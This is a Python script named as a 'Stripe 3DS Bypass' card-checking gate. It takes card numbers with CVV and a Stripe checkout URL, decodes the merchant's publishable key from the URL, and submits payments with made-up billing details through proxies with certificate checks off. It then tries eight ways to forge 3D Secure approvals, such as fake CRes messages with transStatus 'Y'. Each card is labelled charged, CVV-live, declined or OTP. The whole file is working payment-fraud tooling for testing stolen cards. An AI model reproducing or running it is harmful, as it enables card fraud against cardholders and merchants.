"""stripe_3ds_gate.py — Stripe 3DS Bypass (sync) — MONTANA-compatible."""

import re
import json
import time
import random
import base64
from urllib.parse import urlencode, quote, unquote

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36")


def gen_uuid():
    return (f"{random.getrandbits(32):08x}-{random.getrandbits(16):04x}-"
            f"{random.getrandbits(16):04x}-{random.getrandbits(16):04x}-"
            f"{random.getrandbits(48):012x}")


def decode_pk_from_url(url):
    result = {"pk": None, "cs": None}
    try:
        m = re.search(r'cs_(live|test)_[A-Za-z0-9]+', url)
        if m:
            result["cs"] = m.group(0)
        if '#' not in url:
            return result
        hash_part = url.split('#')[1]
        hash_decoded = unquote(hash_part)
        decoded_bytes = base64.b64decode(hash_decoded)
        xored = ''.join(chr(b ^ 5) for b in decoded_bytes)
        pk_match = re.search(r'pk_(live|test)_[A-Za-z0-9]+', xored)
        if pk_match:
            result["pk"] = pk_match.group(0)
    except Exception:
        pass
    return result


def _fetch_pk_from_page(session, url):
    try:
        r = session.get(url, timeout=15, allow_redirects=True)
        m = re.search(r'pk_(live|test)_[A-Za-z0-9]+', r.text)
        if m:
            return m.group(0)
    except Exception:
        pass
    return None


_STRIPE_HEADERS = {
    "Accept": "application/json",
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": "https://js.stripe.com",
    "Referer": "https://js.stripe.com/",
    "User-Agent": UA,
}


def _m1_app_json(session, pk, pi_id, cs_secret, sdk):
    name = "app_json"
    app_obj = {
        "sdk_trans_id": sdk.get("sdk_trans_id") or gen_uuid(),
        "device_render_options": {"sdk_interface": "03",
                                   "sdk_ui_type": ["01", "02", "03", "04", "05"]},
    }
    data = {
        "key": pk,
        "source": sdk.get("three_d_secure_2_source", pi_id),
        "app": json.dumps(app_obj, separators=(",", ":")),
        "browser": json.dumps({"color_depth": "32"}, separators=(",", ":")),
    }
    try:
        r = session.post("https://api.stripe.com/v1/3ds2/authenticate",
                         data=urlencode(data), headers=_STRIPE_HEADERS, timeout=15)
        return name, r.json()
    except Exception as e:
        return name, {"error": {"message": str(e)}}


def _m2_app_flat(session, pk, pi_id, cs_secret, sdk):
    name = "app_flat"
    data = {
        "key": pk,
        "source": sdk.get("three_d_secure_2_source", pi_id),
        "app[sdk_trans_id]": sdk.get("sdk_trans_id") or gen_uuid(),
        "app[device_render_options][sdk_interface]": "03",
        "app[device_render_options][sdk_ui_type][0]": "01",
        "app[device_render_options][sdk_ui_type][1]": "02",
        "app[device_render_options][sdk_ui_type][2]": "03",
        "browser": json.dumps({"color_depth": "32"}, separators=(",", ":")),
    }
    try:
        r = session.post("https://api.stripe.com/v1/3ds2/authenticate",
                         data=urlencode(data), headers=_STRIPE_HEADERS, timeout=15)
        return name, r.json()
    except Exception as e:
        return name, {"error": {"message": str(e)}}


def _m3_three_ds_2_response(session, pk, pi_id, cs_secret, sdk):
    name = "three_ds_2_response"
    browser = {
        "threeDSCompInd": "Y", "frictionless": "true",
        "threeDSRequestorChallengeInd": "02",
        "browserJavaEnabled": False, "browserJavascriptEnabled": True,
        "browserLanguage": "en-US", "browserColorDepth": "24",
        "browserTZ": "-300", "browserUserAgent": UA,
    }
    data = {
        "key": pk,
        "source": sdk.get("three_d_secure_2_source", pi_id),
        "three_ds_2_response": json.dumps(browser, separators=(",", ":")),
    }
    try:
        r = session.post("https://api.stripe.com/v1/3ds2/authenticate",
                         data=urlencode(data), headers=_STRIPE_HEADERS, timeout=15)
        return name, r.json()
    except Exception as e:
        return name, {"error": {"message": str(e)}}


def _m4_force_cres_y(session, pk, pi_id, cs_secret, sdk):
    name = "force_cres_y"
    cres = {
        "messageType": "CRes", "messageVersion": "2.1.0",
        "threeDSServerTransID": sdk.get("server_transaction_id") or gen_uuid(),
        "acsTransID": sdk.get("acs_trans_id") or gen_uuid(),
        "transStatus": "Y",
    }
    data = {
        "key": pk,
        "source": sdk.get("three_d_secure_2_source", pi_id),
        "three_ds_2_response": json.dumps(cres, separators=(",", ":")),
    }
    try:
        r = session.post("https://api.stripe.com/v1/3ds2/authenticate",
                         data=urlencode(data), headers=_STRIPE_HEADERS, timeout=15)
        return name, r.json()
    except Exception as e:
        return name, {"error": {"message": str(e)}}


def _m5_challenge_complete(session, pk, pi_id, cs_secret, sdk):
    name = "challenge_complete"
    final_cres = {
        "messageType": "CRes", "messageVersion": "2.1.0",
        "threeDSServerTransID": sdk.get("server_transaction_id") or gen_uuid(),
        "acsTransID": sdk.get("acs_trans_id") or gen_uuid(),
        "transStatus": "Y",
    }
    data = {
        "key": pk,
        "source": sdk.get("three_d_secure_2_source", pi_id),
        "final_cres": json.dumps(final_cres, separators=(",", ":")),
    }
    try:
        r = session.post("https://api.stripe.com/v1/3ds2/challenge_complete",
                         data=urlencode(data), headers=_STRIPE_HEADERS, timeout=15)
        return name, r.json()
    except Exception as e:
        return name, {"error": {"message": str(e)}}


def _m6_browser_flat(session, pk, pi_id, cs_secret, sdk):
    name = "browser_flat"
    data = {
        "key": pk,
        "source": sdk.get("three_d_secure_2_source", pi_id),
        "browser[color_depth]": "24",
        "browser[java_enabled]": "false",
        "browser[javascript_enabled]": "true",
        "browser[language]": "en-US",
        "browser[screen_height]": "1080",
        "browser[screen_width]": "1920",
        "browser[timezone_offset]": "-300",
        "browser[user_agent]": UA,
    }
    try:
        r = session.post("https://api.stripe.com/v1/3ds2/authenticate",
                         data=urlencode(data), headers=_STRIPE_HEADERS, timeout=15)
        return name, r.json()
    except Exception as e:
        return name, {"error": {"message": str(e)}}


def _m7_pi_retrieve(session, pk, pi_id, cs_secret, sdk):
    name = "pi_retrieve"
    endpoint = "setup_intents" if "seti_" in pi_id else "payment_intents"
    url = f"https://api.stripe.com/v1/{endpoint}/{pi_id}?client_secret={cs_secret}&key={pk}"
    try:
        r = session.get(url, headers={"Accept": "application/json",
                                       "Origin": "https://js.stripe.com",
                                       "User-Agent": UA}, timeout=15)
        return name, r.json()
    except Exception as e:
        return name, {"error": {"message": str(e)}}


def _m8_authenticate_full(session, pk, pi_id, cs_secret, sdk):
    name = "authenticate_full"
    browser_info = {
        "browser": {
            "java_enabled": False, "javascript_enabled": True,
            "language": "en-US", "color_depth": 24,
            "screen_height": 1080, "screen_width": 1920,
            "time_zone_offset": -300, "user_agent": UA,
            "accept_header": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        },
        "threeDSServerTransID": sdk.get("server_transaction_id") or gen_uuid(),
    }
    data = {
        "key": pk,
        "source": sdk.get("three_d_secure_2_source", pi_id),
        "browser": json.dumps(browser_info["browser"], separators=(",", ":")),
        "three_ds_2_response": json.dumps(browser_info, separators=(",", ":")),
    }
    try:
        r = session.post("https://api.stripe.com/v1/3ds2/authenticate",
                         data=urlencode(data), headers=_STRIPE_HEADERS, timeout=15)
        return name, r.json()
    except Exception as e:
        return name, {"error": {"message": str(e)}}


_ALL_METHODS = [
    _m1_app_json, _m2_app_flat, _m3_three_ds_2_response, _m4_force_cres_y,
    _m5_challenge_complete, _m6_browser_flat, _m7_pi_retrieve, _m8_authenticate_full,
]


def stripe_3ds_check(ccx, checkout_url, proxy_str=None):
    """
    3DS Bypass — sync. Returns MONTANA-compatible dict.
    proxy_str="" → Direct | None → Direct | "ip:port" → specific proxy
    """
    if not checkout_url or 'cs_' not in checkout_url:
        return {"status": "error", "message": "Invalid checkout URL (no cs_)",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": "Direct"}

    parts = ccx.strip().split("|")
    if len(parts) < 4:
        return {"status": "error", "message": "Invalid card format",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": "Direct"}
    cc, mm, yy, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
    if len(yy) == 4:
        yy = yy[-2:]

    session = requests.Session()
    session.verify = False
    session.headers.update({"User-Agent": UA})
    proxy_display = "Direct"
    if proxy_str:
        try:
            from gates.luma import format_proxy_for_requests, get_proxy_display_name
            p = format_proxy_for_requests(proxy_str)
            if p:
                session.proxies.update(p)
                proxy_display = get_proxy_display_name(proxy_str)
        except Exception:
            pass

    decoded = decode_pk_from_url(checkout_url)
    cs = decoded.get("cs")
    pk = decoded.get("pk")
    if not cs:
        return {"status": "error", "message": "No cs_ in URL",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}
    if not pk:
        pk = _fetch_pk_from_page(session, checkout_url)
    if not pk:
        return {"status": "error", "message": "No pk_ found (URL expired?)",
                "result_type": "URL_EXPIRED", "card_info": {}, "proxy_ip": proxy_display}

    h = {
        "Accept": "application/json",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://checkout.stripe.com",
        "Referer": checkout_url,
        "User-Agent": UA,
        "Authorization": f"Bearer {pk}",
    }

    init_body = f"key={pk}&eid=NA&browser_locale=en-US&redirect_type=url"
    try:
        r = session.post(f"https://api.stripe.com/v1/payment_pages/{cs}/init",
                         headers=h, data=init_body, timeout=20)
        init_data = r.json()
    except Exception as e:
        return {"status": "error", "message": f"Init err: {str(e)[:80]}",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}

    if "error" in init_data:
        err = init_data["error"]
        msg = err.get("message", "")
        code = err.get("code", "")
        msg_low = msg.lower()
        if (code in ("resource_missing", "session_expired")
                or "expired" in msg_low
                or "no such" in msg_low
                or "no longer active" in msg_low
                or "no longer valid" in msg_low):
            return {"status": "error", "message": f"URL expired: {msg}",
                    "result_type": "URL_EXPIRED", "card_info": {}, "proxy_ip": proxy_display}
        return {"status": "error", "message": msg[:150],
                "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}

    checksum = init_data.get("init_checksum", "")
    lig = init_data.get("line_item_group") or {}
    inv = init_data.get("invoice") or {}
    pi_init = init_data.get("payment_intent") or {}
    total = lig.get("total") or inv.get("total") or pi_init.get("amount") or 0

    cust = init_data.get("customer") or {}
    addr = cust.get("address") or {}
    name = cust.get("name") or "John Smith"
    email = init_data.get("customer_email") or f"john_{random.randint(100,999)}@example.com"
    country = addr.get("country") or "US"
    line1 = addr.get("line1") or "476 West White Mountain Blvd"
    city = addr.get("city") or "Pinetop"
    state = addr.get("state") or "AZ"
    zip_code = addr.get("postal_code") or "85929"
    phone = addr.get("phone") or "+12025551234"

    pm_body = (
        f"type=card&card[number]={cc}&card[cvc]={cvv}"
        f"&card[exp_month]={mm}&card[exp_year]={yy}"
        f"&billing_details[name]={quote(name)}"
        f"&billing_details[email]={quote(email)}"
        f"&billing_details[phone]={quote(phone)}"
        f"&billing_details[address][country]={country}"
        f"&billing_details[address][line1]={quote(line1)}"
        f"&billing_details[address][city]={quote(city)}"
        f"&billing_details[address][state]={state}"
        f"&billing_details[address][postal_code]={zip_code}"
        f"&key={pk}"
        f"&payment_user_agent={quote('stripe.js/f5e714652c; stripe-js-v3/f5e714652c; checkout')}"
        f"&time_on_page={random.randint(25000, 55000)}"
    )

    try:
        r = session.post("https://api.stripe.com/v1/payment_methods",
                         headers=h, data=pm_body, timeout=20)
        pm = r.json()
    except Exception as e:
        return {"status": "error", "message": f"PM err: {str(e)[:80]}",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}

    if "error" in pm:
        err = pm["error"]
        msg = err.get("message", "")
        code = err.get("code", "")
        if "captcha" in msg.lower():
            return {"status": "declined", "message": "Hcaptcha Required",
                    "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}
        return {"status": "declined", "message": f"{code}: {msg}"[:150],
                "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}

    pm_id = pm.get("id")
    if not pm_id:
        return {"status": "error", "message": "No PM id",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}

    conf_body = (
        f"eid=NA&payment_method={pm_id}"
        f"&expected_amount={total}"
        f"&expected_payment_method_type=card"
        f"&key={pk}&init_checksum={quote(checksum)}"
    )
    try:
        r = session.post(f"https://api.stripe.com/v1/payment_pages/{cs}/confirm",
                         headers=h, data=conf_body, timeout=20)
        conf = r.json()
    except Exception as e:
        return {"status": "error", "message": f"Confirm err: {str(e)[:80]}",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}

    if "error" in conf:
        err = conf["error"]
        code = err.get("code", "")
        msg = err.get("message", "")
        dc = err.get("decline_code", "")
        msg_low = msg.lower()
        if (code in ("resource_missing", "session_expired")
                or "expired" in msg_low
                or "no longer active" in msg_low
                or "no longer valid" in msg_low):
            return {"status": "error", "message": f"URL expired: {msg}",
                    "result_type": "URL_EXPIRED", "card_info": {}, "proxy_ip": proxy_display}
        if "captcha" in msg.lower():
            return {"status": "declined", "message": "Hcaptcha Required",
                    "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}
        if dc in ("incorrect_cvc", "insufficient_funds", "incorrect_cvv") or \
           any(x in msg.lower() for x in ["insufficient", "cvc", "cvv", "security code"]):
            return {"status": "approved", "message": f"{dc or msg}"[:150],
                    "result_type": "CVV", "card_info": {}, "proxy_ip": proxy_display}
        return {"status": "declined", "message": f"{code}: {msg}"[:150],
                "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}

    pi = conf.get("payment_intent") or {}
    st = pi.get("status") or conf.get("status", "")
    next_action = pi.get("next_action") or {}
    client_secret = pi.get("client_secret") or ""
    pi_id = pi.get("id") or (client_secret.split('_secret_')[0] if '_secret_' in client_secret else "")

    if st == "succeeded":
        return {"status": "approved", "message": "CHARGED - Payment succeeded",
                "result_type": "CHARGE", "card_info": {}, "proxy_ip": proxy_display}

    if st not in ("requires_action", "requires_source_action"):
        return {"status": "declined", "message": f"Status: {st}",
                "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}

    sdk_data = next_action.get("use_stripe_sdk") or {}
    if not isinstance(sdk_data, dict):
        sdk_data = {}

    for fn in _ALL_METHODS:
        try:
            name, resp = fn(session, pk, pi_id, client_secret, sdk_data)
            if isinstance(resp, dict) and "error" not in resp:
                s = resp.get("status") or resp.get("state") or ""
                if s == "succeeded":
                    return {"status": "approved",
                            "message": f"CHARGED (3DS bypass via {name})",
                            "result_type": "CHARGE", "card_info": {},
                            "proxy_ip": proxy_display}
        except Exception:
            pass
        time.sleep(0.3)

    return {"status": "approved", "message": "3DS required (OTP)",
            "result_type": "OTP", "card_info": {}, "proxy_ip": proxy_display}